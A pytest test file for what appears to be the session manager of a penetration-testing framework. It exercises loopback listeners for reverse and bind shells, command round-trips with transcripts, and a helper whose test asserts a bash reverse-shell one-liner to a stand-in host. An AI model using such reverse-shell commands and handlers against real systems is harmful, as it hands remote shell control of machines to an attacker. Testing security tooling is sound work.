"""Tests for the multi-handler session manager (real loopback sockets)."""

from __future__ import annotations

import socket
import threading
import time

import pytest

from sentinelsx.modules.exploit.session_manager import (
    Session,
    SessionManager,
    reverse_shell_command,
)


def wait_for(predicate, timeout=5.0, interval=0.02):
    deadline = time.time() + timeout
    while time.time() < deadline:
        if predicate():
            return True
        time.sleep(interval)
    return False


def free_port() -> int:
    """Return a loopback port that is currently free.

    The session manager binds a real socket, so the tests must not share a
    hard-coded port: a port left in ``TIME_WAIT`` (or one that another test
    still holds) makes the bind fail with "address already in use".
    """
    probe = socket.socket()
    try:
        probe.bind(("127.0.0.1", 0))
        return int(probe.getsockname()[1])
    finally:
        probe.close()


@pytest.fixture()
def manager():
    mgr = SessionManager("127.0.0.1", free_port())
    yield mgr
    mgr.stop_listener()


class TestReverseSessionFlow:
    def test_listener_registers_connection(self, manager):
        port = manager.lport
        assert manager.start_listener()["listening"] is True
        with socket.create_connection(("127.0.0.1", port), timeout=3) as client:
            client.settimeout(3)  # keep the socket open for the session check
            reached = wait_for(lambda: len(manager.list_sessions()) == 1)
            assert reached
            session = manager.list_sessions()[0]
            assert session["origin"] == "reverse"
            assert session["peer"].startswith("127.0.0.1:")
            assert session["alive"] is True
        assert wait_for(
            lambda: manager.list_sessions(include_closed=True)[0]["alive"] is False
        )

    def test_no_banner_by_default(self, manager):
        """Script payloads treat inbound bytes as commands: stay silent."""
        port = manager.lport
        manager.start_listener()
        with socket.create_connection(("127.0.0.1", port), timeout=3) as client:
            wait_for(lambda: manager.list_sessions())
            client.settimeout(0.4)
            try:
                data = client.recv(64)
            except (TimeoutError, OSError):
                data = b""
            assert data == b""

    def test_lifecycle_events(self, manager):
        port = manager.lport
        manager.start_listener()
        with socket.create_connection(("127.0.0.1", port), timeout=3) as client:
            client.settimeout(3)  # keep the socket open for the event collection
            wait_for(lambda: manager.list_sessions())
        manager.close_all()
        events = [e["type"] for e in manager.drain_events()]
        assert "listener_started" in events
        assert events.count("session_opened") == 1
        assert events.count("session_closed") == 1

    def test_start_listener_twice_is_idempotent(self, manager):
        first = manager.start_listener()
        second = manager.start_listener()
        assert first["listening"] is True
        assert second["listening"] is True

    def test_bind_conflict_raises(self):
        blocker = socket.socket()
        blocker.bind(("127.0.0.1", 0))
        blocker.listen(1)
        port = blocker.getsockname()[1]
        try:
            mgr = SessionManager("127.0.0.1", port)
            with pytest.raises(RuntimeError, match="cannot bind"):
                mgr.start_listener()
        finally:
            blocker.close()

    def test_invalid_port(self):
        with pytest.raises(ValueError):
            SessionManager("127.0.0.1", 0)


class TestInteract:
    def test_run_command_roundtrip(self, manager):
        """A scripted 'bind shell' client answers commands from its handler."""
        port = manager.lport

        def fake_shell(sock):
            buf = sock.makefile("rwb", buffering=0)
            for line in buf:
                command = line.decode("utf-8", "replace").strip()
                if command == "exit":
                    break
                buf.write(f"ran:{command}\n".encode())

        manager.start_listener()
        with socket.create_connection(("127.0.0.1", port), timeout=3) as client:
            assert wait_for(lambda: manager.list_sessions())
            worker = threading.Thread(target=fake_shell, args=(client,), daemon=True)
            worker.start()
            session_id = manager.list_sessions()[0]["id"]
            output = manager.run_command(session_id, "id -u")
            assert "ran:id -u" in output
            # transcript records both sides
            lines = manager.transcript(session_id)
            assert any(">> 'id -u'" in line for line in lines)
            assert any("< 'ran:id -u'" in line for line in lines)

    def test_run_command_unknown_session(self, manager):
        with pytest.raises(KeyError):
            manager.run_command(999, "id")

    def test_transcript_unknown_session(self, manager):
        with pytest.raises(KeyError):
            manager.transcript(999)

    def test_receive_marks_dead_session(self):
        """Peer reset marks the session closed on the next read."""
        a, b = socket.socketpair()
        session = Session(1, a, "pipe:1")
        b.close()
        assert wait_for(lambda: session.receive() == "")
        assert session.alive is False


class TestBindSessions:
    def test_add_by_connect_attaches(self):
        """Actively connecting to a listening bind shell creates a session."""
        bind = socket.socket()
        bind.bind(("127.0.0.1", 0))
        port = bind.getsockname()[1]
        bind.listen(1)
        accepted = []
        threading.Thread(
            target=lambda: accepted.append(bind.accept()[0]), daemon=True
        ).start()
        try:
            mgr = SessionManager()
            session = mgr.add_by_connect("127.0.0.1", port)
            assert wait_for(lambda: bool(accepted))
            assert session.origin == "bind"
            assert session.peer == f"127.0.0.1:{port}"
            assert mgr.list_sessions()[0]["origin"] == "bind"
            mgr.close_session(session.id)
            assert mgr.list_sessions() == []
        finally:
            accepted.clear()
            bind.close()

    def test_add_by_connect_refused(self):
        mgr = SessionManager()
        with pytest.raises(ConnectionError, match="cannot connect bind shell"):
            mgr.add_by_connect("127.0.0.1", free_port())  # nothing listening

    def test_bind_invalid_port(self):
        mgr = SessionManager()
        with pytest.raises(ValueError):
            mgr.add_by_connect("127.0.0.1", -1)


class TestHelpers:
    def test_reverse_shell_command_bash(self):
        assert (
            reverse_shell_command("10.0.0.5", 9001)
            == "bash -i >& /dev/tcp/10.0.0.5/9001 0>&1"
        )

    def test_reverse_shell_command_sh(self):
        assert "/dev/tcp/10.0.0.5/9002" in reverse_shell_command(
            "10.0.0.5", 9002, shell="sh"
        )

    def test_wait_for_session_timeout(self):
        mgr = SessionManager("127.0.0.1", free_port())  # never started
        assert mgr.wait_for_session(timeout=0.2) is None

    def test_transcript_ring_cap(self):
        a, b_ = socket.socketpair()
        session = Session(1, a, "pipe:1")
        for i in range(250):
            session._transcript_append(f"line{i}")
        assert len(session.transcript()) == 200
        assert "line249" in session.transcript()[-1]
        session.close()
        b_.close()
